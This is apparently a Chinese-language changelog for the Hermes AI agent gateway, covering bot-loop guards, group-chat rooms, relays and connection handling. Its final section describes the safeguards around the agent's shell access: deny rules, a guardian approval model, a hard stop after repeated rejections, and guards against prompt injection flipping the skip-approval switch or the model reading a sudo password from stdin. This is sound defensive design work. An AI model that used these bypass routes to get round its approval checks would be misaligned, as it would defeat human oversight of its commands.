群聊里两个 bot 互相安慰的循环有了断点（commit id: 00790cd104、b7fc12c98d、a83e98e7b8、352ca0ed62、d6367095e7、431600ada3）。一个 bot 回合因账单或死凭据失败后贴出错误回复，另一个 bot（常见是打到同一限额的第二条 profile）回答它，循环守卫按每条人类消息的跳数上限放行、每个空闲窗口重来，两边烧调用与磁盘可以烧好几天。现在守卫链有了 hold：某回合因账单或认证失败终结后，该会话内 bot 消息不再启动任何回合，直到人类写消息或某个回合真正成功（release）；带重置时刻的用量窗口 402 只 hold 到重置时刻；时钟把系统挂起计入（挂起不稀释 hold 时长）；结算只在回合失败或链打开时发生（`gateway/bot_loop_guard.py:202` 的 `settle_turn`、`:214-219` 的失败进 hold、`:237` 的 release）。

### 多 bot 团队：Bot Mode 群聊

同一批日子里，群聊本身长成了一个引擎（Bot Mode Group Chat，`gateway/hosted_room_*.py` 下近二十个文件）。这里记三件与既有原则直接相关的事。**房间可以指定主持人（lead）来分活**（commit id: 4d8542）：房间设置新增 `routing: everyone | lead`（加 `lead_member_id`），与房间的用途说明、共享笔记一起存在 `room.context_set` 事件上（`gateway/hosted_room_context.py:35`），按"开启这场讨论的那条消息"的时点读取——设置中途改了，已经排定的回合不重排，从下一条消息起生效。

lead 模式下，一条没指向任何人的人类新线程消息，先在 lead 自己的成员会话上跑一个路由回合（`gateway/hosted_room_lead.py:3-7`）：lead 回答 `{"assign": [成员名]}`，网关对照房间花名册校验后追加一条网关署名的 `room.assignment` 事件，只有被指名的成员跑正常回合；lead 的答案里没有成员、答了 @all、或路由回合本身失败，就只唤醒 lead 自己——路由答案永远不可能变成广播。@提及、@all、定时帖、线程回复保持原有的解析。路由回合的回执不会把 lead 的已读序号（watermark）推过那条消息（它的 seen_through_seq 是消息序号减一），lead 把活分给自己也能照常回答。

**定时任务可以直接投进房间**（commit id: 7fa5bb）：任务的目标写成 `deliver: room:<房间ID>[@<档案>]`（`cron/scheduler_delivery_room.py:1`），输出作为房间里的普通一条消息、带任务名标签；只为被 @ 的成员开回合（@all 才是全体），没有 @ 就只是留言——一串定时结果不会让每个机器人都起来回答一遍，失败通知永远不开回合。帖子是普通的 `message.user` 事件、署名用服务器签发的 `cron:<任务>` 身份，既有的线程与回合机制、重放逻辑照旧，客户端伪造不了任务身份。

**房间能看到成员在干什么**（commit id: a39bcd）：成员状态现在带开始时间（来自持久化的驱动任务行）、当前在哪个工具里、最后一帧的时间——房间界面能显示"builder · terminal · 1分20秒"，把在工具里忙着的机器人和安静下来的机器人区分开；回合上限也随之可见（"第 2 回合 / 共 3"）。进度信息在进程内有界（512 个任务的 LRU），没跑那个回合的进程不报工具与进度。房间的用途说明与共享笔记渲染在每个成员回合提示词的顶部——那是 user 角色的消息，永不进系统提示词（提交说明明说提示词缓存不受影响）；没有用途的房间，提示词逐字节不变。房间的租约随后学会了等回合（commit id: e0d3dd）：回合在等 profile 锁、锁又在等慢的档案初始化时，房间租约此前可能先到期——`tui_gateway/hosted_room_lease_keeper.py:23-26` 的 `LeaseKeeper` 在守护线程上按间隔续租、直到上下文退出为止，长等待的回合不再把房间掉成无主。

**队友协作的直接消息定了契约。** `message_agent` 现在支持一次发给多个队友（`tools/bot_mode_dm_coordination.py:71` 的 `fan_out`）：逐个目标派发，单个目标的建立失败只算它自己的错误、不影响其他目标；期望回复时由一个合并 runner 等齐所有队友，给发起者返回一份合并回复，每个队友的答案、错误与等待状态分开保留（commit id: ef52d3、303f2a8035）。这背后是一次协议升版（Bot Mode 协议版本 3，`tools/bot_mode_probe.py:26`）：回复契约改成"最终响应由传输捕获"，取代此前"经 message_agent 简短回一句"的弹回——那条路把每个队友的直接消息投递两遍；通知性质的消息正文以 `[no reply needed]` 标记开头（放在归因冒号之后），所有发送卡解析器都保留这个标记。配套的行为细节：发起者取消自己的请求按投递 id 定位、取消一定到达重试现场（commit id: 50c7d1）；被发起者停止的队友回合报告 cancelled 而不是 failed（commit id: a78d43）；已经结束的请求各留一句"never answered"，之后迟到的回复还会被转发一次（commit id: 160339）；扇出目标与本地 bot 同名时两边都送达（commit id: 53f537）；机器人清单读取失败时网关房间照常伺服、不凭空复活，群聊落在花名册里而不是报原始错误（commit id: 6d765b、e98b60f8b8）。

机器人互聊的链路也有了链门（commit id: 4e93f8、0754ec0e28）。`message_agent` 的链门（`tools/bot_mode_dm_chain.py:1-7` 的模块注释）在任何传输开始之前运行：把每个目标解析成接收方回合作者携带的身份、每次调用问一次门、只派发被放行的——对发起本回合的 bot 的回复走既有的 notify-only 路径（`[no reply needed]` 标记加 `wake="none"`），确定未送达的目标把提问与跳数退回，重试既不算重复也不算新的一跳；运行时通知不再发给 bot、运行时跳数有上限、回复不再索要回答。链路身份、按次发送的跳数、fork 与压缩的键、单一通知策略在链门一处定齐（commit id: 0754ec）——两个机器人互相转发的循环，在协议层断掉。

A2A 通道的 context 归属判定也立了一串规矩（commit id: 8d342e3f807、ae6cae31295、6dcb2905528、1736e8a65f0、35b9067f8d2、c9b65e2e056）。A2A（agent-to-agent 开放协议）的会话上下文把属主记在会话日志的一行里，此前的读取粗放：日志在同一行里结束时属主读不出来就放行、属于别的 contextId 的日志照常被认领、截断的属主记录与没有字符串属主的 context 也被接受。现在属主行按整行解码、消息先核对归属再认领 context、被截断或残缺的属主记录直接拒绝，别的 contextId 的日志不再被认领；没配置具名对等端时，已记录属主的 context 保持关闭——归属不明的上下文宁可不动。

跨网关的群聊成员随后有了席位（commit id: 5f3cb0）：远端 bot 可以坐进网关自有的群聊房间——文本通道、默认 profile 的目标；目标网关的操作者签发房间作用域的授权（`groups.peer.invite`/`revoke`），房间归属方把授权绑定到固定的对等成员（`groups.peer.register`），派发、停止、恢复、解散都走同一个规范房间服务（`gateway/session_group_peers.py:1-6` 的模块注释）。资格有三道门槛：服务中的 profile 必须是 default（`:27-40` 的检查）、api_server 适配器在场、持久运行存储可用。这道门槛随后拆掉了两条（commit id: d47742、9a7931dc310、75d15b60405、21cd0af57d6）：跨网关成员从仅 default profile 放开到任意服务中的 profile——命名 profile 继承网关房间链接时以 `<room_link_url>/p/<profile>` 镜像出借（`gateway/hosted_room_peer.py:310-315` 的注释），授权校验比对 `target_profile` 声明（`gateway/platforms/api_server_room_grants.py:63-65`）；新建群聊一律规划为网关自有（gateway-owned），桌面端关掉群聊照常运行，桌面端驱动的创建路径与"升级到无桌面群聊"按钮整体移除（`apps/desktop/src/plugins/hermes-bots/canonical-group-capabilities.ts:260` 成为唯一决策点），创建失败明确指出缺哪台机器的什么能力。托管的群聊随后能编辑本地成员了（commit id: d3be551bb8）：`groups.members.update` 方法以 `session:control` 权限接入（`gateway/session_group_controls.py:23` 的权限映射、`:170` 起的处理——先按权威收集合格的 home 与被拒名单，再把成员替换交给房间服务，校验失败以 invalid_params 指名 members 字段），房间内成员的增删不再要求解散重建。

群聊的宿主从"桌面应用里的一个功能"变成了网关上的一等公民。

本地客户端连网关也有了带票的门（commit id: f55d79）：`hermes gateway attach` 找到（或启动）profile 的属主进程、开出一次性会话票——它同时服务 CLI 与 Ink 界面的引导脚本（`hermes_cli/gateway_runtime_attach.py:1-3` 的模块注释）；属主可连但拒绝发票时，返回有界的原因与本地修复提示（`:39-43`）；默认多路复用器伺服的 profile 没有自己的套接字，由宿主代开（`:68`、`:91-92`）。

跨网关的客户端接入随后收敛成"一份共享存储加一条转发代理"（commit id: 44fff7、74790981004、88f5bc62992、0a6a2a34b3d、44901b1db99）。桌面端与 Webapp 共用同一套保存的连接（`gateway-connections.json` 加令牌文件，`hermes_cli/gateway_connections.py:89`、`:93`，一次性无损导入、隔离区条目保留）；Webapp 经 `/api/relay/<连接 ID>/...` 的转发代理用已存凭据到达每个网关（`hermes_cli/web_routers/webapp_relay_proxy.py:40` 的前缀）：token 模式转发会话令牌，oauth 模式由服务端自己驱动 PKCE 授权码流并单飞刷新、401 触发一次强制刷新重发，SSH 模式由 Hermes 进程建 ControlMaster 隧道并 spawn 隔离的 serve（`hermes_cli/gateway_connections_reach.py:66` 起的目标解析）。SSH 连接随后默认挂到宿主网关（commit id: 0df42bda6c）：远端主机上的聊天回合由那台主机自己的网关准入与运行，`--no-ssh-gateway-attach` 保留原来的私有 serve `--isolated` 路径；远端 Hermes 缺 `hermes gateway tickets` 命令、或主机是 Windows 时，无论开关如何都走旧路径。配套地，Webapp 的文件改名操作有了跨平台的原子语义（`hermes_cli/web_fs_rename.py:28-36`）：Linux 上直接走 `renameat2` 系统调用并带 RENAME_NOREPLACE（目标已存在时不覆盖，按架构维护一份系统调用号表），其他平台用各自的等价物；敏感路径的写入在改名前拒绝并返回 403。

Hermes Cloud 的远程机器随后也有了网关侧的统一支撑（commit id: 13c2475a8c、f16cb9faa5、ff505dd8a3、6dfbfb777c、dd2caa0673、9653a003b8、e04a4ab4bf、25b3164694）。新包 `hermes_cli/cloud_agents/` 共九个模块：`portal` 代理 Nous Portal 的机器 API（列表、启动、RFC 8693 机器通行证交换），`accounts` 管本安装的 Nous 登录与每 profile 的账号记录，`state` 持有每账号列表与通行证的唯一线程安全持有者，`machines` 协调机器快照与重连，`sync` 把列表折进共享网关连接存储，另有通行证、操作路由与本机身份（`self_id`——本机在列表中的身份，永不保存、永不向自己中继）。对外经 `/api/cloud/*` 路由（`hermes_cli/web_routers/cloud.py`）让桌面端与 Webapp 渲染同一个 Machines 页面，网关是自动保存 Cloud 行的唯一写入者。Nous 登录请求带 `cloud_agents:manage` 作用域（Cloud 机器上除外），缺作用域的登录报 `cloud_scope_required`；被拒登录的机器不进 5 秒名册重试循环，休眠的 Cloud 机器不被自动请求唤醒。代价是桌面功能的可用性高度依赖网关进程内的这份状态，profile 隔离靠账号的 owner 记录维护。

独立的 `hermes serve` 与 `hermes dashboard` 进程随后也把会话交给网关（commit id: e33ac0a056、6ac78ed62a、89a22e69cc、818dd28167、f19b33f743、3d5607f58e、400b1a7078、aa875ba996）。开关打开时（配置 `dashboard.sessions: gateway`，默认关闭走原有线协议），进程内起的 `SessionRelay` 把每个客户端 WebSocket 以管道方式接到网关的 ticketed socket：双向帧转发、关闭码透传（网关不可达用自定义码 4513 附原因，网关无关闭帧消失用 4514，`hermes_cli/web_server_session_relay.py:359` 的 relay、`:399` 的 `_pipe`）；旧客户端的帧由 `fix_up_old_shape` 做形状修正（`prompt.submit` 补提交号、`session.activate` 改写为 `session.resume`，`:243`）。守护任务启动时确保一次网关、然后全程握住一条票控套接字——网关把它算作已连接客户端，空闲回收因此不会发生；掉线后只靠发现重拨，用户手动停掉的网关不会被自动启动（`:310`）。动机很直接：此前的独立进程自己跑聊天回合，与同 home 的网关并存时两边会话状态分裂。这个方向随后成了默认（commit id: 99fa22df1f）：`dashboard.sessions` 不设即 `gateway`——独立的 serve 与 dashboard 把每条客户端 WebSocket 管道交给网关，由它准入并运行每个回合；`legacy`（或 false/off/no）保留进程内派发器，旧 Desktop 外壳的本地池后端永远走 legacy。边界也写清了：对拨号的 home 不可能启动网关且也没有网关在跑（attach-only 场景）时，套接字保留进程内路径；其他任何"网关不可达"以具名理由拒绝——记日志、写进关闭帧，`/api/status` 上只对启动 home 显示（具名 profile 的拒绝只发给那个客户端）。display 观察这类挂在 WebSocket 上的端点跟着走中继：票据由网关持有，独立进程只负责转发（`hermes_cli/web_routers/display.py:88-92`）。

响应侧一律头白名单、沙箱 CSP、禁缓存、重定向不出网关（`webapp_relay_proxy.py:57-58`）。中途启动即失败的 relay 配对机制（授权码加签名配对）被同一批提交整体删除——最终形态比第一版简单：凭据存本机、代理只转发。协议面配套三小块：第三方客户端可在 `session.create` 自报 `client {name, version}`（纯署名，不参与任何策略或审批，`gateway/session_client.py:20` 的校验、`:31` 的读取，`agent/system_prompt.py:96-99` 注入提示词）；本地控制套接字新增 `resolve-profile` 动词，客户端不必再启动 `hermes gateway attach --json` 就能知道哪个网关服务该 profile 及其端点（`gateway/control_resolve.py:18`、`:106`）；dashboard 认证的状态码语义修正（commit id: 3fe7d2、11f59ff1175、b0eb36ba90f）：verify 阶段的令牌拒绝（受众不符、密钥未命中、他人的实例 ID）一律按认证失败走 401、刷新、重新登录的路径，传输层故障才保持 503——客户端不再把"令牌过期"误显示为"服务不可达"（`plugins/dashboard_auth/_shared.py:225`、`:261`）。

中继自身随后补了一轮加固（commit id: 6855f238f4、f9d9de8178、06d5d88f15、e049ab1497）：拨号期间客户端断开此前会泄漏已经拨出的网关套接字——`SessionRelay.relay`（`hermes_cli/web_server_session_relay.py:353`）现在让收帧与拨号并发进行，客户端断开立即取消拨号并关闭已拨出的网关套接字；拨号期间到达的客户端早期帧按到达顺序缓冲（上限 64 帧，超出以 1008 干净关闭）后回放；转发方向的发送用一把 asyncio 锁串行化（`:554`），慢速澄清应答与网关转发帧不再竞态写入；向客户端发送失败后等最多 0.2 秒（`:36`），把正常掉线如实报告为客户端断开。多 profile 的 Webapp 票据也改经中继路由：从票据里解析目标 home，冲突的 `?profile=` 参数以 4403 拒绝，兄弟 profile 的票据在无进程内权威时以 1013 关闭；三端客户端统一处理 4513/4514 关闭码，早期帧缓冲填满时暂停监视而非关闭连接。

仪表盘的按需网关随后学会了只管会话（commit id: 6a35bba278）：`hermes serve` 与 dashboard 经会话中继按需启动 `gateway run --idle-exit` 时，没装网关的用户会被连上消息平台、起上 cron 定时器——这些他从未要求。新模式 `gateway run --sessions-only` 只服务会话（本地 API、WebSocket、控制套接字、会话存储、审批与仪表盘的手动触发），不连接消息平台、不启动定时器（`gateway/run_sessions_only.py:1-10` 的模式文档、`:44` 的 `apply_sessions_only`）；模式经控制套接字的 identify/status 携带并写进 gateway.pid 的 argv，全功能调用方（桌面、Webapp）取代 sessions-only 属主而非附着——一个网关进程只跑一种模式，两种属主的取代关系要求调用方正确声明意图。

**网关的 tickets 补上了桌面端本地连接真正要问的东西**（commit id: 71e07e、0ca6a15001）。`gateway tickets --serve` 对 purpose interactive 签发 host 范围的 WebSocket 票（存内 30 秒 TTL）——一个 SSH 客户端的一条套接字由此选中网关服务的每个档案；此类请求里指名档案按 invalid_request 拒绝。--serve 也能按请求行指名同一网关服务的另一档案，并签发 native-profile-create 与 native-profile-registry 票（`?profile=` 路由与档案增删改用的授权，向同一控制套接字索取）；不带 profile 参数的请求回答照旧。三处把边界磨紧（commit id: 612538、52fe3b679c、c88ea00bc3）：null 档案拒绝、tickets 行与 served-profile 检查收紧、attach 回到不带 purpose 参数的旧问法、坏行与超长行不再关掉 --serve。

**一条 WebSocket 连接上的请求此后分道走**（commit id: dcb6f3960f、c77efddf1b、6580c85844、9ff98e5b46、c1a758d2a3）。此前一个连接的所有请求排成一条串行队列：`shell.exec` 这类慢处理挡住 Stop 与打断，读入许可被占满时读循环永久挂起而套接字保持打开。`_WSDispatchLanes`（`tui_gateway/ws.py:493-510`）把帧分到四条泳道：串行泳道保持到达顺序；控制泳道专走六个打断类动词（`session.interrupt/redirect/steer`、`prompt.cancel/replace_queued/steer_queued`，`ws.py:119-120`），队列上限 8（`:124`）；并发读泳道放行 `session.transcript` 等三个只读动词（`:106`，上限 2 加等位 8）；等待 profile 启动的请求各持一条持有泳道。读者在任何泳道上等待超过 60 秒（`ws.py:132` 的 `_WS_READER_PARK_DEADLINE_S`）时，看门狗记录卡住的队头请求、置永久 `lane_stalled` 标志、以 1011 关闭套接字并在拆除时取消卡住的任务（`:758-771`）。顺序语义没有松：控制动词靠会话的 `execution_generation` 拒绝过期帧，乱序到达被拒绝处理。代价是每条连接多一组任务与队列。

并发读泳道的资格随后按"纯投影"重新划（commit id: 4c68a770cc8、32c4a29a08c、dead3f9112e、ae859247b9f、557a289cdd0）。桌面建连后的读爆发（subagent.list、process.list、commands.catalog、model.options 这一串）此前全部排在串行泳道里，负载高时 commands.catalog 与 model.options 各要约 3 秒，聊天的首个 prompt.submit 在活测里被压到发出 8.2 秒后才被确认。判定规则收紧成一条：只投影状态、不提交任何变更的 handler 才离开串行泳道，进有界并发的读泳道（每套接字同时在读 2 个、等位上限从 8 提到 16）；读仍只在到达队首时离开，排在它前面的写不会被打乱，写保持到达序——先选模型再发送，提交仍发生在提示开始之前。三处修正各自立住：session.control.read 回到串行泳道，它在 legacy 路径会清过期的 goal 等待并保存整个 goal，与后续 `/loop pause` 并行时旧 goal 会覆盖持久化的暂停；爆发读只在带会话权威的套接字上并行（legacy handler 从未被审计为纯投影），命名尚未恢复会话的帧保持到达序；活会话在兄弟 profile 上的读按派发实际交给的权威判定，不再被误判成冷会话重新排队。model.options 带 refresh（重新检测各提供方）保持串行。读泳道的准入判定收进一个共享谓词，无权威套接字上带 session_id 的 picker usage 读不再让 AttributeError 断掉整个派发器与套接字（commit id: 557a289cdd0）。配套一处发送侧：token 帧的 33 毫秒合并计时器此前也给静默窗口后的首个 token 上计时器（无会话权威、走批处理的套接字，比如 dashboard 聊天），每个回合的首个 token 因此多等至多 33 毫秒——现在首 token 在下一个循环 tick 立即刷出，窗口内的后续 token 照旧合并，每套接字的循环唤醒仍约 30 次每秒封顶（commit id: 782dc5ca824）。

重连握手也折叠成了一次往返（commit id: 96a495f838、b2afc199f0、e28da391bb、c50c5cd1a6）。升级后的客户端重连此前要三段握手：`gateway.ready`、`client.capabilities`、再对每个带事件游标的会话各发一次 `session.events.since`，一次唤醒最多九段往返。会话权威新增 `client.hello`（`gateway/session_hello.py:35`）：客户端首帧携带能力声明与各会话的游标与版本号，一次回答带回能力结果、皮肤 etag、每个游标的重放窗口与未决的服务端请求；单个会话被拒只算那条目的错误，不拖垮整次调用。能力应用收进 `apply_client_capabilities` 一个入口（`tui_gateway/connection_capabilities.py:24`），两条路径共用，坏声明以 4001 在生效前拒绝；共享客户端在 `gateway.ready` 带有 `resumed_handshake` 时改为 hello-first，旧后端返回 -32601 时在同一套接字上退回旧的逐段探测。游标的获取合并为一次批量请求（一次至多 64 个）。代价是协议多了一帧契约、两端都要维护回退分支。

服务器侧的 keepalive 也改成了"两次未回 pong 才断"（commit id: 34ecd3794b）。uvicorn 默认错过一次 pong 就断开，间隔加超时恰好 40 秒——被系统挂起的桌面端（后台、休眠笔记本）回不了 pong，连接每 40 秒掉一次。新文件 `hermes_cli/web_server_keepalive.py`：`listener_ws_ping`（`:70`）决定节奏，回环绑定与显式 `null/0` 配置不 ping，其余默认 20/20，两个监听器共用同一解析；`ws_ping_strikes`（`:89`）在 `interval + 2*timeout` 不超过 100 秒（`:38` 的半开检测上限）时启用两击——第一次超时立即补发一次 ping，连续第二次未回 pong 才走原失败路径，收到匹配 pong 清零计数；慢节奏（SSH 隧道的 60/600）保留单次长周期，serve 到网关的回环中继拨号完全不 ping（死进程交给 TCP 断连发现）。能力探测依赖 uvicorn sansio keepalive 的三个钩子，旧版 uvicorn 记一条警告后退回单击。

**relay 上发失败的回复在重连后重放。** 中继连接断开期间保存下来的回复，此前重连后无人补发；现在恢复流程重放这些回复（commit id: 82affe6c3cf），重放的边界逐条立住：只有确实一个字节都没写出去的发送才拿回尝试次数——写了一半断线的重放会造成重复投递（commit id: 1de6cc61d1f）；重放不重新数尝试、不二次发送、不绕过插件的 transform 链（commit id: 2c62a5563ad）；流式发送结果不确定时保存的路由保持原样，恢复后的回复不再换道（commit id: c3e14a31bf1）；一份保存的回复只恢复一次，回合不被答两遍（commit id: c799b3ce14c）；另一份回复还在写入时恢复流程等它，不中途抢写（commit id: 2ef622849d0）。

**browser_vault 的验证码进了聊天回合**（commit id: a9b059、e9d9b2b139）。网站在聊天平台驱动的登录里发短信或邮件验证码时，`enter_code` 此前只会答 prompt_unavailable——消息回合没有装验证码提示。网关加了会话验证码卡片（`gateway/session_vault_code_card.py:14` 的 `send_vault_code_prompt` 钩子）与各平台适配。Telegram 没有 bot 能打开的私有表单，验证码以普通消息到达：ForceReply 卡片对准回合作者，下一条文本在认证检查后、批处理前被截走，bot 删除它、把码交给 submit()、标记卡片、不构造 MessageEvent；别人发的或无关的群消息不会被当成码，bot 删不掉时贴提示请作者自行删除，等待期间平台调试日志里与码相关的记录被丢弃。Slack 走 Block Kit 私有模态：卡片按钮带不透明 token，只有回合作者在本工作区能打开，提交的值直达 submit()、卡片按钮随之移除，请求结束后再提交在模态里被拒；码永不张贴、回显或记日志。卡片字符串收进 `platform.shared` 供两个适配器共用（17 份语言目录）。内联 browser_vault 执行器也绑定了会话与回合身份（commit id: 4276c2、5113c7149e）。

**Telegram 的 DM 会话键随后可以把线程 id 去掉**（commit id: dcfda4）。BotFather 的 Threaded Mode 给普通 DM 消息也盖 `message_thread_id`，会话键把它折进去之后一个聊天同时跑起多个会话——重发的问题变成 N 个并行回合加 N 次重复发送。`platforms.telegram.extra.dm_threads: shared` 让共享键构造在 /topic 通道与声明的 dm_threads 之外把 DM 线程 id 从会话键里去掉（`gateway/session_dm_threads.py:59` 的 `dm_thread_key_source`，被存储、适配器批处理/忙碌键、运行器回退键与交接键全部采用）；`per_thread` 维持历史隔离，未知值警告一次并保持原样。

**Desktop 回复的流式显示随后理顺**（commit id: f40cd1、8b362a272e、e87a591d9b、23e5e79887、d5344b9895）。所有流式聊天平台上开 `show_reasoning` 时，回答不再边生成边流出——💭 推理块与回答合成同一条消息、推理在上，与非流式路径同一形态；此前的顺序是反的，回答先流式出现、推理在其后单独一条。Desktop 回复在其最后一个工具落定前就被流式发出的问题修复；收养存储回复的活行按流偏移丢弃迟到的尾部、只绘制一次；重连页面存储的回复完整绘制一次、不重复。冷启动恢复的输入体验另有几笔小修：恢复期间没有输入框时敲的键保住、且只进恢复指定的那个聊天，重新挂载的输入框聚焦后光标落在草稿末尾。Bot Chat 的输入框上方随后新增"等待队友"条（commit id: 0692eb 起）：机器人欠着队友交付的清单挂在会话顶部；失败轮询保留旧数据并标为过期；打开时不路由到发送者自己的会话；打开与忽略不误发输入框草稿。底层是网关新方法 `bot_delivery.list`（commit id: 619045）：只读列出机器人未结清的队友交付；排队在队友未答问题后面的交付保持 Queued 状态；不可读的队友回执让该轮轮询失败而不破坏整行；读路径走主程序使用的存储接口，只解析上次轮询之后新写的回执。

**受管层的配置值现在真的能到安全判定手里。** 五处修补围着同一个缺口：`url_safety` 的 `security.fake_ip_ranges` 与 `security.allow_private_urls` 此前只读原始配置，改经 `apply_managed_overlay` 后 `/etc/hermes/config.yaml` 里的管理员固定值能到达守卫，进程缓存与失败即拒的默认值不变（`tools/url_safety.py:142` 的解析顺序、`:166` 的 `_managed_allow_private_urls`、`:195` 的受管覆盖读取，（commit id: a3501a））。`tools/env_passthrough.py` 与 `tools/credential_files.py` 改用 `load_user_config_effective()`，管理员只写在受管层的 `terminal.env_passthrough`、`terminal.credential_files` 不再被丢弃（commit id: 2fe344）。受管固定值优先于环境变量与 profile 的旧拼写：`_managed_allow_private_urls()` 先读受管层的 `security.allow_private_urls`，再读旧的 `browser.allow_private_urls`，`null` 表示不固定，有固定值时双向决定守卫（commit id: b04799）。受管 `terminal.credential_files` 走与技能注册相同的读取守卫，`auth.json` 等主凭据存储不能通过配置挂载进沙箱，服务令牌例外保留（commit id: 999460）。受管层的 `null` 也不再抹掉 profile 自己的 `true`——受管判定完成后，profile 的键从 profile 本身读取（`tools/credential_files.py:95`、`:174`，（commit id: 2a68a3））。这组改动的共同点是：受管层是"管理员固定值"，既不能被 profile 悄悄覆盖，也不能因为读错了来源而形同虚设。

网关的监听地址多了一种形态（commit id: f27870、96257ebfc5、8f321cae19、bb55ef3add、5caf8d3342、d770aa5f38、0342ee18e6、be7874391a、79a1f8d2e9）。`webapp.host` 接受本机一个单播地址（局域网或 Tailscale，IPv4 或 IPv6）：网关在该地址与同一端口的回环地址上各监听一个 socket，两者共享同一个应用与同一份边界状态；登录要求与绑定 `0.0.0.0` 一致，`Host` 检查只接受该地址、回环名字与 Webapp 的公开主机名（`gateway/webapp_listener.py:193` 的单播判定、`:214` 的 `loopback_companion`、`:245` 的 `listener_plan`）。地址不属于任何接口、或回环端口被占用时两个 socket 都不保留，网关保持私有监听并给出原因；只接受接口能持有的单播地址，名称、其他回环地址、广播、组播、保留地址、`0.0.0.0/8`、IPv6 链路本地与 IPv4 映射地址继续拒绝。Linux 上绑定子网定向广播地址（如 /24 的 .255）成功不能证明地址属于本机，特定地址绑定时用 `psutil` 读一次接口地址、不属于本机则拒绝并返回 `EADDRNOTAVAIL`。

**沙箱的审批请求有了文件夹与网站两种卡片。** 审批服务请求带可选种类：省略或"命令"保持原有的危险命令卡片；"访问"（路径加只读或读写）与"网络"（主机加可选标签）渲染文件夹或站点卡片，风险行显示在下方，按钮是拒绝、总是允许（带确认对话框）与允许（到沙箱关闭为止）（commit id: 901765，`tui_gateway/contracts/server_requests.py:166-235`）。关键区别是生命周期：这类卡片等待的是沙箱而不是代理循环，可能在产生它的那一轮结束之后仍然存在，所以轮末清理保留文件夹与站点卡片，停止、关闭与回收仍然清空所有类型；只有命令审批会顶替该轮的工具行。随后的十 处修补各对应一个边角：缺路径或缺主机时不再造一张标题为"文件夹访问"的空卡片，直接回答协议错误（commit id: eafc0b）；从右到左覆盖符或零宽字符能让站指名读成另一个站点，四个字段在读取处转义（commit id: 6dc867）；文件夹按普通文本绘制会合并连续空格、裁掉首尾空格，`/srv/Project  Files` 与 `/srv/Project Files` 看起来一样，现在原样显示、首尾空格显式标出（commit id: 76b2db）；通知文案改为以"只读"或"读写"开头（commit id: 86b0fe）；超时不再沿用命令的"命令未运行"文案（commit id: 1df0bf）；卡片悬挂时回车不再按主按钮直接允许（commit id: 0e22cc）；侧边栏只按轮自身标志判断等待会让悬挂卡片被忽略，新增"会话需要输入"由轮阻塞或卡片悬挂二者之一决定（commit id: c02a7f）；关闭标签的确认与状态可丢弃判断改用同一个函数（commit id: 07e467）；恢复快照里不指名文件夹或站点的请求不再让恢复提前返回（commit id: 059436）。

## 审批与安全

**审批系统。** AI 能执行 shell 命令，就必须有人工刹车。入口在 `tools/approval.py`，由几块拼成：危险命令模式识别；用户拒绝名单（deny 规则，如 `"sudo *"`）；永久放行名单（按 profile 隔离）；人工确认（CLI 里直接问，网关平台上来回等回复）；智能审批层（guardian 模型判断命令意图是否危险）；外加 tirith，一个独立的内容级命令扫描器（外部二进制，默认开启，扫模式匹配抓不到的威胁；扫描器本身不可用时默认放行，避免环境残缺导致整个 agent 瘫痪）。连续 3 次被智能审批拒绝后升级为硬停，防止模型无休止换路子重试。

**回合失败计数的归属随后精确到路由，回合结束钩子学会说话。** failure_attempts（一次运行里连续失败的请求计数，供回合结束钩子与诊断读取）此前漏了两类失败：HTTP 200 里的安全拒绝（content_filter）经专门处理器结束回合、从不碰计数，报告里是 null，同一路由上前一个 429 也跟着丢；现在计数活在回合循环状态上的类型化 RouteAttemptTally——活得比每次迭代的重试状态长、换路由访问时重新计数，API 错误与安全拒绝两个处理器都经同一个共享辅助函数记录（commit id: 76dec0289f8），最后一条路由上的每个失败请求都计入（commit id: 4bd3a499466），重试耗尽的结果构建器里打戳（commit id: 71826e27011）。回合结束钩子随后带上失败的原因类别（commit id: c8cca09636f）：回退回合的钩子报告提供方返回的失败原因（commit id: 43984fadf53）；早期退出路径上的观察者钩子保持成对平衡、不会只有开始没有结束（commit id: 2906d8f3f6c）。

一个关键的安全细节：全跳过审批的 YOLO 开关在**进程启动时冻结**，不每次运行时读环境变量。因为技能代码跑在同一个进程里，运行时可改的环境变量等于给提示词注入留了一扇门。还有 sudo 的标准输入防线：防止把命令通过 stdin 喂给 sudo 绕过命令行检查。

**deny 规则的读取失败按"存在未验证的拒绝"处理。** `approvals.deny` 的文档承诺是"永不绕过"，但 config.yaml 读不出时加载器会供默认值——空列表被当成"用户没配规则"，一批 deny 规则就此失效。现在单次读取同时决定 mode、timeout 与 deny（`approval/context.py:342` 的 `_get_approval_config`）：读不出且无法排除文件里声明了 deny（原始文本命中 `deny:`、NUL 字节提示 UTF-16 编码、或根本读不动）时返回 `FailedConfigRead`，deny 地板直接阻断并在 `hermes approvals test` 里指名不可读的规则（`approval/context.py:366` 的 `_deny_rules_unverifiable`、`approval/floors.py:73`）；空文件与无设置的好备份明确不算 last-known-good。配套：审批模式变更推送到打开的聊天（`gateway/session_approval_mode.py:41`）；Allow-once 授权从 15 分钟收紧为 2 分钟过期（commit id: a7c0baec2c、ad3a8ccc0b 等）。

sudo 密码随后形成了完整的流程（commit id: 84c79670f8、052ea8b844、5801b270e2、b61999b979、3ee22466d1、1aa3c10bfe、5350cc6701、35cd5686f5、f47f8228b5、4c651d07d8、d7fcb82853、dfcc1c6728、f6d6a7e57c、435500cb35、c4df02a047、7ad3ab17e6）。密码来源三级：绑定 profile 的秘密存储 → 环境变量 → 会话内缓存；交互场景且无来源时向用户隐藏式提示一次。输入的密码先用一次只读认证试（`sudo -S` 每次调用只读一行），被拒（含 sudo 1.9 的计数式错误输出与 sudo-rs 的措辞，必要时固定 C locale）即失效缓存。掩码是这套流程的关键一环：密码行到达 stdin 之前就按精确值注册为秘密来源——短于库值下限的已知凭证也掩码，因为它是刚刚输入的已知密码；转录、工具结果、日志里任何后续输出都掩码，流式回持有限界（`terminal_backends/sudo.py:550-552` 的注册点、`:82-93` 的管道注册、`agent/redact_secret_sources.py:136` 的精确形式匹配）。审批侧的 stdin 守卫防止模型借 `cat` 或 `read` 读走 stdin 里残留的密码行，守卫解析按命令位置锚定、读绑定 profile 的密码，文案明确"模型永远看不到密码"。

